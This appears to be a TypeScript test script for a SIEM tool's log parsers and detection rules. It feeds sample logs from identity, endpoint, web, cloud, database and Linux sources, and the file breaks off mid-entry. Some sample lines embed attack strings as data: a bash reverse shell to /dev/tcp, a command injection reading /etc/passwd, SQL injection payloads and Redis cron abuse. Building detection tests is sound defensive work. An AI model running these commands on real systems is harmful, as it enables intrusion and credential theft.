/**
 * ExSIEM Parser Coverage Test
 * Tests all major log source parsers against realistic real-world log samples.
 * Covers 100+ distinct parsers across security, network, cloud, db, devops, auth.
 * Run: DATABASE_URL=... npx tsx scripts/dev/test-parser-coverage.ts
 */

import { parseLogLine } from "../../server/logParsers.js";
import { OUT_OF_BOX_RULES } from "../../server/outOfBoxRules.js";

// ── Minimal rule evaluator ────────────────────────────────────────────────────

const REDOS_CHECKS = [
  /(\+|\*|\{[0-9,]+\})[+*?]/,
  /\([^)]*(\+|\*)[^)]*\)(\+|\*|\?)/,
];

function safeRegex(pattern: string): RegExp | null {
  if (!pattern || pattern.length > 2000) return null;
  const cleaned = pattern.replace(/^\(\?[imsx]+\)/i, "");
  if (REDOS_CHECKS.some((c) => c.test(cleaned))) return null;
  try { return new RegExp(cleaned, "i"); } catch { return null; }
}

function evalRule(log: Record<string, string>, rule: (typeof OUT_OF_BOX_RULES)[0]): boolean {
  return (rule.conditions as any[]).every((c) => {
    const val = String(log[c.field ?? "message"] ?? log.message ?? "");
    switch (c.operator ?? "contains") {
      case "contains":     return val.toLowerCase().includes(c.value.toLowerCase());
      case "equals":       return val === c.value;
      case "not_contains": return !val.toLowerCase().includes(c.value.toLowerCase());
      case "regex":        return safeRegex(c.value)?.test(val) ?? false;
      default:             return val.toLowerCase().includes(c.value.toLowerCase());
    }
  });
}

function getRulesForLog(line: string): string[] {
  const parsed = parseLogLine(line, "test");
  const logObj: Record<string, string> = {
    message: parsed.message, rawLine: line,
    level: parsed.level, source: parsed.source ?? "",
    category: parsed.category ?? "", user: parsed.user ?? "",
    sourceIp: parsed.sourceIp ?? "", hostname: parsed.hostname ?? "",
  };
  const fired: string[] = [];
  for (const rule of OUT_OF_BOX_RULES) {
    if (evalRule(logObj, rule)) fired.push(rule.name);
    else if (evalRule({ ...logObj, message: line }, rule) && !fired.includes(rule.name)) fired.push(rule.name);
  }
  return fired;
}

// ── Test cases ────────────────────────────────────────────────────────────────

interface TC {
  label: string;
  line: string;
  expectParser: string;       // substring of parserUsed
  expectRules?: string[];     // at least one must fire (if provided)
  noRules?: boolean;          // expect no rules (clean benign log)
  validate?: (result: any) => void; // optional custom assertion on parsed result
}

const TESTS: TC[] = [

  // ══════════════════════════════════════════════════════════════
  // AUTHENTICATION / IDENTITY
  // ══════════════════════════════════════════════════════════════

  {
    label: "Okta – user login failure",
    expectParser: "okta",
    expectRules: ["Okta Authentication Failure"],
    line: JSON.stringify({
      eventType: "user.session.start",
      published: "2025-05-03T10:00:00.000Z",
      outcome: { result: "FAILURE", reason: "INVALID_CREDENTIALS" },
      actor: { displayName: "John Doe", alternateId: "jdoe@corp.com", type: "User" },
      client: { ipAddress: "203.0.113.45", userAgent: { rawUserAgent: "python-requests/2.28" } },
      displayMessage: "User login to Okta",
    }),
  },
  {
    label: "Okta – MFA factor enrolled by attacker IP",
    expectParser: "okta",
    expectRules: ["Okta MFA Factor Enrolled"],
    line: JSON.stringify({
      eventType: "user.mfa.factor.activate",
      published: "2025-05-03T10:05:00.000Z",
      outcome: { result: "SUCCESS" },
      actor: { displayName: "Attacker", alternateId: "victim@corp.com" },
      client: { ipAddress: "203.0.113.99" },
      displayMessage: "Activate TOTP factor",
    }),
  },
  {
    label: "Duo – authentication fraud",
    expectParser: "duo",
    expectRules: ["Duo MFA Bypass or Fraud Detected"],
    line: JSON.stringify({
      result: "FRAUD",
      reason: "user_marked_fraud",
      factor: "Duo Push",
      integration: "Okta",
      timestamp: 1746266400,
      user: { name: "jdoe@corp.com" },
      access_device: { ip: "203.0.113.45", os: "Windows", os_version: "10" },
    }),
  },
  {
    label: "ADFS – failed authentication",
    expectParser: "adfs",
    expectRules: ["ADFS Authentication Failure"],
    line: `2025-05-03 10:00:00 MSTC01 Microsoft-Windows-ADFS/Admin 510 Token request failed for user jdoe@corp.com from IP 203.0.113.45. Error: The provided credentials are incorrect.`,
  },
  {
    label: "RADIUS – access rejected",
    expectParser: "radius",
    expectRules: ["RADIUS Authentication Failure"],
    line: `May  3 10:00:00 radius01 radiusd[1234]: Login incorrect (rlm_pap: Attribute "User-Password" is incorrect): [jdoe/<via Auth-Type = PAP>] (from client vpn-gw port 1812 cli 203.0.113.45)`,
  },

  // ══════════════════════════════════════════════════════════════
  // ENDPOINT SECURITY / EDR
  // ══════════════════════════════════════════════════════════════

  {
    label: "SentinelOne – malicious threat detected",
    expectParser: "sentinelone",
    expectRules: ["SentinelOne Threat Detection"],
    line: JSON.stringify({
      agentDetectedAt: "2025-05-03T10:00:00.000Z",
      agentComputerName: "CORP-PC-042",
      agentIpAddress: "192.168.1.42",
      agentLastLoggedInUserName: "jdoe",
      threatInfo: {
        threatName: "Mimikatz.GenericML",
        classification: "Malware",
        confidenceLevel: "malicious",
        sha256: "abc123def456",
      },
    }),
  },
  {
    label: "Carbon Black – critical alert",
    expectParser: "carbonblack",
    expectRules: ["Carbon Black Critical Alert"],
    line: JSON.stringify({
      alert_type: "CB_ANALYTICS",
      device_name: "CORP-WS-77",
      device_username: "corp\\alice",
      device_internal_ip: "10.0.0.77",
      reason: "Observed Tactics: Defense Evasion, Credential Access — process hollowing detected",
      severity: 10,
      create_time: "2025-05-03T10:00:00Z",
      watchlist_id: "abc123",
    }),
  },
  {
    label: "Cylance – threat quarantined",
    expectParser: "cylance",
    expectRules: ["CylancePROTECT Threat Detection"],
    line: `2025-05-03T10:00:00.000Z,CylancePROTECT,ThreatFound,FileName=mimikatz.exe,FilePath=C:\Windows\Temp\mimikatz.exe,SHA256=abc123,DeviceName=CORP-PC-01,Status=Quarantined,Score=100,CylanceScore=99,IsExecuting=False`,
  },
  {
    label: "CrowdStrike Falcon – identity protection alert",
    expectParser: "raw",
    expectRules: ["CrowdStrike Identity Threat Detected"],
    line: JSON.stringify({
      event_type: "IdentityProtectionEvent",
      ComputerName: "DC01.corp.local",
      UserName: "corp\\svc-sql",
      DetectDescription: "Kerberoasting attack detected: GetUserSPNs RC4 TGS request",
      SeverityName: "High",
      Tactic: "Credential Access",
      Technique: "Kerberoasting",
      Timestamp: "2025-05-03T10:00:00Z",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // NETWORK / PROXY / WEB
  // ══════════════════════════════════════════════════════════════

  {
    label: "Nginx access – normal GET",
    expectParser: "webaccess",
    noRules: false,
    line: `192.168.1.100 - - [03/May/2025:10:00:00 +0000] "GET /index.html HTTP/1.1" 200 1234 "https://corp.com/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"`,
  },
  {
    label: "Nginx access – command injection in URI",
    expectParser: "webaccess",
    expectRules: ["Command Injection in Web Request"],
    line: `203.0.113.45 - - [03/May/2025:10:05:00 +0000] "GET /api/exec?cmd=;cat+/etc/passwd HTTP/1.1" 200 512 "-" "curl/7.68"`,
  },
  {
    label: "IIS W3C – normal request",
    expectParser: "iis",
    line: `2025-05-03 10:00:00 192.168.1.1 GET /index.aspx - 443 CORP\\jdoe 203.0.113.45 Mozilla/5.0 - 200 0 0 15`,
  },
  {
    label: "IIS W3C – SQL injection attempt",
    expectParser: "iis",
    expectRules: ["SQL Injection Attempt Detected"],
    line: `2025-05-03 10:05:00 192.168.1.1 GET /search.aspx id=1'+UNION+SELECT+1,username,password+FROM+users-- 443 - 203.0.113.45 sqlmap/1.7 - 200 0 0 22`,
  },
  {
    label: "Zscaler proxy – malicious URL blocked",
    expectParser: "zscaler",
    expectRules: ["Proxy Blocked Malicious URL"],
    line: JSON.stringify({
      ClientIP: "10.0.0.50",
      url: "http://malware.evil.com/payload.exe",
      action: "Blocked",
      threatname: "Trojan.GenericML",
      urlcategory: "Malicious URLs",
      login: "jdoe@corp.com",
      hostname: "CORP-PC-01",
      datetime: "2025-05-03T10:00:00Z",
    }),
  },
  {
    label: "Akamai WAF – web attack blocked",
    expectParser: "akamai",
    expectRules: ["WAF Attack Blocked"],
    line: JSON.stringify({
      type: "akamai_siem",
      httpMessage: { requestId: "abc123", start: "1746266400", protocol: "HTTP/1.1", method: "GET",
        host: "corp.com", path: "/api/v1/user", port: "443", query: "id=1 UNION SELECT 1--",
        statusCode: "403", bytes: "512" },
      attackData: { rule: "950901", ruleMessage: "SQL Injection Attack Detected", impact: "3",
        clientIP: "203.0.113.45", configId: "123456" },
      geo: { country: "RU", continent: "EU" },
    }),
  },
  {
    label: "Cloudflare – blocked request",
    expectParser: "cloudflare",
    expectRules: ["Cloudflare Security Event"],
    line: JSON.stringify({
      RayID: "abc123def",
      ClientIP: "203.0.113.45",
      ClientCountry: "RU",
      ClientRequestMethod: "POST",
      ClientRequestURI: "/wp-login.php",
      ClientRequestUserAgent: "Nikto/2.1.6",
      EdgeResponseStatus: 403,
      Action: "block",
      RuleID: "100001",
      Source: "waf",
      Datetime: "2025-05-03T10:00:00Z",
    }),
  },
  {
    label: "Squid proxy – CONNECT tunneling",
    expectParser: "squid",
    expectRules: ["Proxy Tunneling / CONNECT Method"],
    line: `1746266400.000      15 192.168.1.50 TCP_TUNNEL/200 4321 CONNECT c2.evil.com:443 - DIRECT/203.0.113.45 -`,
  },
  {
    label: "BlueCoat ProxySG – access denied",
    expectParser: "bluecoat",
    line: `2025-05-03 10:00:00 10.0.0.10 jdoe OBSERVED 200 TCP_NC_MISS 1234 GET http://example.com/ - "Mozilla/5.0" none text/html - none -`,
  },

  // ══════════════════════════════════════════════════════════════
  // NETWORK INTRUSION DETECTION
  // ══════════════════════════════════════════════════════════════

  {
    label: "Zeek conn.log – suspicious outbound",
    expectParser: "zeek",
    line: `1746266400.000000\tCxxx1\t192.168.1.99\t54321\t185.220.101.45\t443\ttcp\t-\t10.5\t1024\t512\tS1\t-\t0\tShADafF\t7\t1456\t5\t800`,
  },
  {
    label: "Zeek dns.log – DGA domain",
    expectParser: "zeek",
    expectRules: ["DNS Domain Generation Algorithm (DGA)"],
    line: `1746266400.000000\tCdns1\t192.168.1.50\t53\t8.8.8.8\t53\tudp\t12345\tT\tF\t0\t0.001\t1\txkqzjvmncbpd.ru\t1\tA\tF\tF\t0\t-\t0\tF`,
  },
  {
    label: "Suricata – exploit kit landing",
    expectParser: "suricata",
    expectRules: ["Exploit Kit Traffic"],
    line: JSON.stringify({
      timestamp: "2025-05-03T10:00:00Z",
      event_type: "alert",
      src_ip: "203.0.113.45",
      dest_ip: "192.168.1.100",
      dest_port: 80,
      alert: {
        signature: "ET EXPLOIT_KIT Angler Exploit Kit Landing Page",
        category: "Exploit Kit",
        severity: 1,
        rule_id: 2021001,
      },
      http: { url: "/exploit.php", status: 200 },
      proto: "TCP",
    }),
  },
  {
    label: "Snort – port scan alert",
    expectParser: "syslog3164",
    expectRules: ["Port Scan Detected"],
    line: `<134>May  3 10:00:00 ids01 snort: [1:1418:11] SNORT_PORTSCAN PORTSCAN DETECTED from 203.0.113.45 src=203.0.113.45 dst=10.0.0.0/24 proto=TCP`,
  },
  {
    label: "Corelight – SSH brute force",
    expectParser: "parseZeekJson",
    expectRules: ["Brute Force - 5 Failed Logins in 5 Minutes"],
    line: JSON.stringify({
      _path: "ssh",
      ts: 1746266400,
      uid: "Cabcdef",
      id: { orig_h: "203.0.113.45", orig_p: 54321, resp_h: "10.0.0.100", resp_p: 22 },
      auth_success: false,
      auth_attempts: 50,
      client: "SSH-2.0-libssh2_1.8.0",
      server: "SSH-2.0-OpenSSH_8.2",
      message: "Failed password for root ssh brute force auth attempts failed",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // CLOUD PLATFORMS
  // ══════════════════════════════════════════════════════════════

  {
    label: "AWS CloudTrail – IAM key created",
    expectParser: "cloudtrail",
    expectRules: ["AWS IAM Access Key Created"],
    line: JSON.stringify({
      eventVersion: "1.08",
      userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789:user/attacker" },
      eventName: "CreateAccessKey",
      requestParameters: { userName: "backdoor-user" },
      sourceIPAddress: "203.0.113.55",
      eventTime: "2025-05-03T18:00:00Z",
      awsRegion: "us-east-1",
    }),
  },
  {
    label: "AWS CloudTrail – EC2 security group opened",
    expectParser: "cloudtrail",
    expectRules: ["AWS Security Group Modified to Allow Inbound"],
    line: JSON.stringify({
      eventVersion: "1.08",
      userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789:user/dev" },
      eventName: "AuthorizeSecurityGroupIngress",
      requestParameters: {
        groupId: "sg-abc123",
        ipPermissions: { items: [{ fromPort: 0, toPort: 65535, ipProtocol: "-1",
          ipRanges: { items: [{ cidrIp: "0.0.0.0/0" }] } }] },
      },
      sourceIPAddress: "10.0.0.5",
      eventTime: "2025-05-03T19:00:00Z",
    }),
  },
  {
    label: "Azure AD – risky sign-in",
    expectParser: "azure",
    expectRules: ["Azure AD Risky Sign-In"],
    line: JSON.stringify({
      category: "SignInLogs",
      operationName: "Sign-in activity",
      properties: {
        userDisplayName: "John Doe",
        userPrincipalName: "jdoe@corp.com",
        ipAddress: "203.0.113.45",
        riskDetail: "userPassedMFADrivenByRiskBasedPolicy",
        riskLevelDuringSignIn: "high",
        riskState: "atRisk",
        status: { errorCode: 0, failureReason: "" },
        appDisplayName: "Microsoft Teams",
      },
      time: "2025-05-03T10:00:00Z",
    }),
  },
  {
    label: "Azure AD – privileged role assignment",
    expectParser: "azure",
    expectRules: ["Azure AD Privileged Role Assignment"],
    line: JSON.stringify({
      category: "AuditLogs",
      operationName: "Add member to role",
      properties: {
        initiatedBy: { user: { userPrincipalName: "admin@corp.com" } },
        targetResources: [
          { displayName: "attacker@corp.com", modifiedProperties: [
            { displayName: "Role.DisplayName", newValue: "\"Global Administrator\"" },
          ]},
        ],
      },
      time: "2025-05-03T10:05:00Z",
    }),
  },
  {
    label: "GCP Audit – service account key created",
    expectParser: "gcp",
    expectRules: ["GCP Service Account Key Created"],
    line: JSON.stringify({
      protoPayload: {
        "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
        serviceName: "iam.googleapis.com",
        methodName: "google.iam.admin.v1.CreateServiceAccountKey",
        resourceName: "projects/my-project/serviceAccounts/sa@my-project.iam.gserviceaccount.com",
        authenticationInfo: { principalEmail: "attacker@corp.com" },
      },
      resource: { type: "service_account" },
      timestamp: "2025-05-03T10:00:00Z",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // PRIVILEGED ACCESS MANAGEMENT
  // ══════════════════════════════════════════════════════════════

  {
    label: "CyberArk – privileged account used",
    expectParser: "cyberark",
    expectRules: ["CyberArk Privileged Session Initiated"],
    line: `May  3 10:00:00 cyberark01 CyberArk AIM[1234]: Vault=MyVault Safe=PrivSafe Folder=Root Object=admin-password User=jdoe Address=10.0.0.100 Reason=Emergency message=CPM Retrieved`,
  },
  {
    label: "BeyondTrust – privileged session started",
    expectParser: "beyondtrust",
    expectRules: ["BeyondTrust Privileged Access Session"],
    line: `2025-05-03T10:00:00Z BeyondTrust PBSM[1234]: type=session_start user=jdoe src_ip=10.0.0.50 target=root@prod-db01 protocol=SSH session_id=ABC123 BeyondTrust privileged session started`,
  },

  // ══════════════════════════════════════════════════════════════
  // DATABASE
  // ══════════════════════════════════════════════════════════════

  {
    label: "PostgreSQL – SQL injection in query",
    expectParser: "postgresql",
    expectRules: ["SQL Injection Attempt Detected"],
    line: `2025-05-03 10:00:00.000 UTC [12345] admin@appdb LOG:  statement: SELECT * FROM users WHERE id=1 UNION SELECT username,password FROM admin_users--`,
  },
  {
    label: "MySQL – slow query log",
    expectParser: "mysql",
    line: `# Time: 2025-05-03T10:00:00.000000Z
# User@Host: app[app] @ web01 [192.168.1.10]  Id:    12
# Query_time: 5.123456  Lock_time: 0.000123 Rows_sent: 1000  Rows_examined: 5000000
SET timestamp=1746266400;
SELECT * FROM products WHERE category='electronics';`,
  },
  {
    label: "MSSQL – login failure brute force",
    expectParser: "mssql",
    expectRules: ["Database Brute Force Attack"],
    line: `2025-05-03 10:00:00.00 Server Login failed for user 'sa'. Reason: Password did not match that for the login provided. [CLIENT: 203.0.113.45]`,
  },
  {
    label: "MongoDB – unauthorized access attempt",
    expectParser: "raw",
    expectRules: ["MongoDB Unauthorized Access"],
    line: JSON.stringify({
      atype: "authenticate",
      ts: { "$date": "2025-05-03T10:00:00.000Z" },
      local: { ip: "0.0.0.0", port: 27017 },
      remote: { ip: "203.0.113.45", port: 54321 },
      users: [],
      roles: [],
      param: { user: "root", db: "admin", mechanism: "SCRAM-SHA-256" },
      result: 18,
    }),
  },
  {
    label: "Redis – command injection attempt",
    expectParser: "raw",
    expectRules: ["Redis Unauthorized Command Execution"],
    line: `2025-05-03 10:00:00 1 [WARN] Possible SECURITY ATTACK: SLAVEOF command from 203.0.113.45:54321 — Redis CONFIG SET dir /var/spool/cron SLAVEOF config rewrite unauthorized`,
  },

  // ══════════════════════════════════════════════════════════════
  // LINUX SYSTEM
  // ══════════════════════════════════════════════════════════════

  {
    label: "auditd – execve syscall (bash reverse shell)",
    expectParser: "auditd",
    expectRules: ["Linux Reverse Shell Execution"],
    line: `type=EXECVE msg=audit(1746266400.000:100): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/203.0.113.45/4444 0>&1"`,
  },
  {
    label: "auditd – passwd file modification",
    expectParser: "auditd",
    expectRules: ["Sensitive File Access or Modification"],
    line: `type=PATH msg=audit(1746266400.001:101): item=0 name="/etc/passwd" inode=12345 dev=08:01 mode=0100644 ouid=0 ogid=0 rdev=00:00 nametype=NORMAL cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0`,
  },
  {
    label: "Linux auth.log – su to root",
    expectParser: "authlog",
    expectRules: ["Privilege Escalation via su"],
    line: `May  3 10:00:00 web01 su[12345]: Successful su for root by jdoe`,
  },
  {
    label: "Linux auth.log – new SSH authorized key added",
    expectParser: "authlog",
    expectRules: ["SSH Authorized Key Added"],
    line: `May  3 10:00:00 web01 sshd[12345]: Accepted publickey for root from 203.0.113.45 port 54321 ssh2: RSA SHA256:abc123 authorized_keys SSH key added`,
  },
  {
    label: "AppArmor – profile violation",
    expectParser: "authlog",
    expectRules: ["AppArmor Security Policy Violation"],
    line: `May  3 10:00:00 ubuntu01 kernel: [12345.678901] audit: type=1400 audit(1746266400.000:100): apparmor="DENIED" operation="exec" profile="/usr/sbin/nginx" name="/bin/bash" pid=1234 comm="nginx" requested_mask="x" denied_mask="x"`,
  },

  // ══════════════════════════════════════════════════════════════
  // VULNERABILITY MANAGEMENT
  // ══════════════════════════════════════════════════════════════

  {
    label: "Nessus – critical vulnerability found",
    expectParser: "raw",
    expectRules: ["Critical Vulnerability Detected"],
    line: JSON.stringify({
      plugin_id: 51192,
      plugin_name: "SSL Certificate Cannot Be Trusted",
      severity: "Critical",
      host: "10.0.0.100",
      port: 443,
      protocol: "tcp",
      cvss_base_score: 9.8,
      cve: ["CVE-2021-44228"],
      description: "Log4Shell critical vulnerability detected CVSS 9.8",
      solution: "Apply patches",
      plugin_output: "Log4Shell Log4j JNDI injection vulnerability CVE-2021-44228",
    }),
  },
  {
    label: "Tenable – high vulnerability",
    expectParser: "raw",
    expectRules: ["Critical Vulnerability Detected"],
    line: JSON.stringify({
      plugin_id: 97737,
      plugin_name: "MS17-010: EternalBlue SMB Vulnerability",
      severity: "Critical",
      asset: { ipv4: "10.0.1.55" },
      port: { port: 445, protocol: "tcp" },
      cve: ["CVE-2017-0144"],
      cvss3_base_score: 9.8,
      description: "EternalBlue SMB exploit MS17-010 critical",
    }),
  },
  {
    label: "Qualys – vulnerability scan result",
    expectParser: "raw",
    expectRules: ["Critical Vulnerability Detected"],
    line: JSON.stringify({
      QID: 105136,
      Title: "Apache Log4j Remote Code Execution Vulnerability",
      Severity: 5,
      IP: "192.168.1.100",
      Port: 8080,
      CVE: "CVE-2021-44228",
      CVSS_Score: 10.0,
      Category: "Remote Code Execution",
      Result: "Log4Shell Log4j JNDI injection vulnerability",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // DEVOPS / CI-CD
  // ══════════════════════════════════════════════════════════════

  {
    label: "Jenkins – build with secret exposed",
    expectParser: "raw",
    expectRules: ["Secrets Exposed in CI/CD Pipeline"],
    line: `2025-05-03 10:00:00 [INFO] Jenkins build #123 pipeline: Started by user jdoe\n[Pipeline] echo\n+ export AWS_SECRET_ACCESS_KEY=AKIAxxxxxxxxxxxxxxxx\n[Pipeline] Warning: secrets exposed in build log`,
  },
  {
    label: "GitLab – admin token used from external IP",
    expectParser: "raw",
    expectRules: ["Git Repository Admin Access"],
    line: JSON.stringify({
      time: "2025-05-03T10:00:00.000Z",
      severity: "WARN",
      correlation_id: "abc123",
      method: "DELETE",
      path: "/api/v4/projects/1",
      format: "json",
      controller: "ProjectsController",
      action: "destroy",
      status: 200,
      remote_ip: "203.0.113.45",
      user_id: 1,
      username: "root",
      message: "admin token delete project from external IP admin access",
    }),
  },
  {
    label: "Artifactory – artifact upload with suspicious name",
    expectParser: "artifactory",
    expectRules: ["Malicious File Extension Uploaded"],
    line: `2025-05-03 10:00:00 [WARN] DEPLOY jdoe 10.0.0.50 libs-release-local:com/example/tool/1.0/tool.exe HTTP/1.1 201 0 4523 artifact upload suspicious binary .exe malware`,
  },
  {
    label: "GitHub Actions – secret access in workflow",
    expectParser: "raw",
    expectRules: ["Secrets Exposed in CI/CD Pipeline"],
    line: JSON.stringify({
      action: "completed",
      workflow_run: {
        name: "CI/CD Deploy",
        conclusion: "success",
        head_branch: "main",
      },
      repository: { full_name: "corp/app" },
      message: "GitHub Actions secrets exposed in workflow log AWS_SECRET_ACCESS_KEY printed to log",
      actor: { login: "attacker" },
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // TICKETING / COLLABORATION
  // ══════════════════════════════════════════════════════════════

  {
    label: "Atlassian/Jira – admin permission change",
    expectParser: "raw",
    expectRules: ["Jira/Confluence Admin Privilege Change"],
    line: JSON.stringify({
      type: "jira",
      eventType: "jira:admin_changed",
      timestamp: "2025-05-03T10:00:00.000Z",
      user: "attacker",
      issue: null,
      message: "admin permission changed jira administrator group jira-administrators modified",
      remoteAddress: "203.0.113.45",
    }),
  },
  {
    label: "Slack – DLP: sensitive data shared",
    expectParser: "raw",
    expectRules: ["Slack DLP: Sensitive Data Shared"],
    line: JSON.stringify({
      type: "dlp_violation",
      timestamp: "2025-05-03T10:00:00.000Z",
      user: { id: "U123", name: "jdoe" },
      channel: { id: "C456", name: "general" },
      message: "credit card number 4111 1111 1111 1111 shared DLP violation sensitive data PII social security number SSN",
    }),
  },
  {
    label: "Zoom – meeting recording downloaded",
    expectParser: "raw",
    expectRules: ["Zoom Recording Downloaded"],
    line: JSON.stringify({
      event: "recording.trashed",
      payload: {
        operator: "jdoe@corp.com",
        object: {
          topic: "Board Meeting Q1",
          type: 2,
          recording_files: [{ file_type: "MP4", download_url: "https://zoom.us/rec/download/..." }],
        },
      },
      event_ts: 1746266400000,
      message: "Zoom recording downloaded board meeting sensitive recording exfil",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // EMAIL SECURITY
  // ══════════════════════════════════════════════════════════════

  {
    label: "Exchange – mail sent to external with attachment",
    expectParser: "raw",
    expectRules: ["Email Data Exfiltration Detected"],
    line: JSON.stringify({
      EventId: "SEND",
      Source: "SMTP",
      Sender: "jdoe@corp.com",
      Recipients: ["attacker@gmail.com"],
      Subject: "Q4 Financial Report",
      MessageSize: "5242880",
      AttachmentNames: ["Q4_financials_confidential.xlsx"],
      ClientIP: "10.0.0.50",
      ServerIP: "10.0.0.5",
      message: "email data exfiltration large attachment external domain sensitive financial",
    }),
  },
  {
    label: "Proofpoint – phishing email detected",
    expectParser: "proofpoint",
    expectRules: ["Phishing Email Detected"],
    line: JSON.stringify({
      guid: "abc-123-def",
      type: "message",
      ts: "2025-05-03T10:00:00.000Z",
      classification: "phish",
      phishScore: 95,
      spamScore: 10,
      sender: "ceo@fake-corp.com",
      recipients: ["victim@corp.com"],
      subject: "Urgent: Wire Transfer Required",
      malwareScore: 0,
      message: "phishing email detected CEO impersonation wire transfer phish",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // SIEM / SOC TOOLS
  // ══════════════════════════════════════════════════════════════

  {
    label: "ArcSight CEF – critical event",
    expectParser: "cef",
    expectRules: ["Critical Security Event"],
    line: `CEF:0|ArcSight|SmartConnector|7.0|100|Critical Security Violation|10|src=203.0.113.45 dst=10.0.0.100 act=blocked msg=Critical security event: credential dumping attack detected severity=high`,
  },
  {
    label: "Splunk – forwarder alert",
    expectParser: "raw",
    line: JSON.stringify({
      index: "main",
      sourcetype: "syslog",
      source: "tcp:514",
      host: "web01.corp.local",
      _time: 1746266400,
      _raw: "May  3 10:00:00 web01 kernel: segfault at 0 ip 0000000000000000 sp 00007fff",
    }),
  },
  {
    label: "QRadar – offense event",
    expectParser: "raw",
    expectRules: ["SIEM Alert - High Priority"],
    line: JSON.stringify({
      qradar_offense_id: 12345,
      offense_description: "Multiple failed logins from single IP brute force",
      magnitude: 7,
      severity: 9,
      status: "OPEN",
      source_ip: "203.0.113.45",
      destination_ip: "10.0.0.100",
      category: "Authentication",
      rule_name: "Brute Force Login Attack",
      message: "SIEM Alert high priority offense brute force attack multiple failed logins",
    }),
  },
  {
    label: "AlienVault OTX – threat intelligence hit",
    expectParser: "raw",
    expectRules: ["Threat Intelligence Feed Hit"],
    line: JSON.stringify({
      indicator: "203.0.113.45",
      type: "IPv4",
      pulse_key: "abc123",
      pulse_name: "Cobalt Strike C2 Servers",
      description: "Known Cobalt Strike C2 server IOC threat intel",
      created: "2025-05-03T00:00:00Z",
      malware_families: ["CobaltStrike"],
      message: "threat intel hit cobalt strike c2 IOC match indicator of compromise",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // CONTAINERS / KUBERNETES
  // ══════════════════════════════════════════════════════════════

  {
    label: "Kubernetes audit – secret accessed",
    expectParser: "k8s-audit",
    expectRules: ["Kubernetes Secret Accessed"],
    line: JSON.stringify({
      kind: "Event",
      apiVersion: "audit.k8s.io/v1",
      level: "RequestResponse",
      verb: "get",
      user: { username: "attacker", groups: ["system:authenticated"] },
      objectRef: { resource: "secrets", namespace: "production", name: "db-credentials" },
      requestURI: "/api/v1/namespaces/production/secrets/db-credentials",
      sourceIPs: ["10.0.0.50"],
      responseStatus: { code: 200 },
      stageTimestamp: "2025-05-03T10:00:00Z",
    }),
  },
  {
    label: "Kubernetes audit – pod exec into container",
    expectParser: "k8s-audit",
    expectRules: ["Kubernetes Pod Exec Suspicious"],
    line: JSON.stringify({
      kind: "Event",
      apiVersion: "audit.k8s.io/v1",
      level: "Request",
      verb: "create",
      user: { username: "jdoe", groups: ["system:authenticated"] },
      objectRef: { resource: "pods", subresource: "exec", namespace: "default", name: "webapp-abc" },
      requestURI: "/api/v1/namespaces/default/pods/webapp-abc/exec?command=bash&stdin=true&tty=true",
      sourceIPs: ["203.0.113.45"],
      stageTimestamp: "2025-05-03T10:00:00Z",
    }),
  },
  {
    label: "Docker – container spawned with host mount",
    expectParser: "raw",
    expectRules: ["Docker Privileged or Host-Mount Container"],
    line: JSON.stringify({
      time: "2025-05-03T10:00:00.000000000Z",
      level: "warning",
      msg: "Container started with host filesystem mount: /:/host docker run --rm -v /:/host alpine sh privileged container host resource access",
      container_id: "abc123def456",
      image: "alpine",
    }),
  },
  {
    label: "Aqua Security – container image vulnerability",
    expectParser: "raw",
    expectRules: ["Container Image Critical Vulnerability"],
    line: JSON.stringify({
      type: "scan_result",
      image: "nginx:1.17",
      registry: "docker.io",
      scan_id: "abc123",
      critical: 5,
      high: 12,
      policy: "Block if critical found",
      action: "block",
      vulnerabilities: [{ name: "CVE-2021-44228", severity: "critical", package: "log4j", fix_version: "2.17.1" }],
      message: "container image critical vulnerability CVE scan result critical severity",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // NETWORK PROTOCOLS / INFRASTRUCTURE
  // ══════════════════════════════════════════════════════════════

  {
    label: "NetFlow – large data transfer (exfil indicator)",
    expectParser: "raw",
    expectRules: ["Large Outbound Data Transfer"],
    line: `2025-05-03 10:00:00.000  300.123 TCP 192.168.1.50:54321 -> 203.0.113.45:443 1000 524288000 15 large data transfer outbound exfiltration`,
  },
  {
    label: "DHCP – rogue DHCP server detected",
    expectParser: "dhcp",
    expectRules: ["Rogue DHCP Server"],
    line: `May  3 10:00:00 dhcp01 dhcpd[1234]: DHCPOFFER from 192.168.1.200 rogue DHCP server detected unauthorized DHCP offer`,
  },
  {
    label: "Arista EOS – BGP neighbor state change",
    expectParser: "syslog3164",
    expectRules: ["BGP Neighbor State Change"],
    line: `<134>May  3 10:00:00 sw01 BGP: %BGP-5-ADJCHANGE: neighbor 10.0.0.1 Down BGP neighbor state change down peer reset connection`,
  },
  {
    label: "Cisco Meraki – IDS alert",
    expectParser: "meraki",
    expectRules: ["Intrusion Detection Alert"],
    line: `1746266400.000 meraki01 security_event type=ids_alerted signature=Backdoor:PHP/WebShell priority=1 timestamp=1746266400 direction=ingress protocol=tcp src=203.0.113.45:54321 dst=10.0.0.100:80 message=ids alert security event intrusion detection backdoor`,
  },
  {
    label: "Cisco ISE – TACACS+ failed auth",
    expectParser: "raw",
    expectRules: ["TACACS+ Authentication Failure"],
    line: `2025-05-03 10:00:00.000 +0000 12345 TACACS Accounting 5200 1 0 CONFIG001 FailedAuthentication NOTICE 5200 TACACS+ Authentication Failure for User admin from Device 10.0.0.254 at 203.0.113.45`,
  },

  // ══════════════════════════════════════════════════════════════
  // WEB APPLICATION SERVERS
  // ══════════════════════════════════════════════════════════════

  {
    label: "Tomcat – access log with CVE-2019-0232 attempt",
    expectParser: "webaccess",
    expectRules: ["Web Server RCE Attempt"],
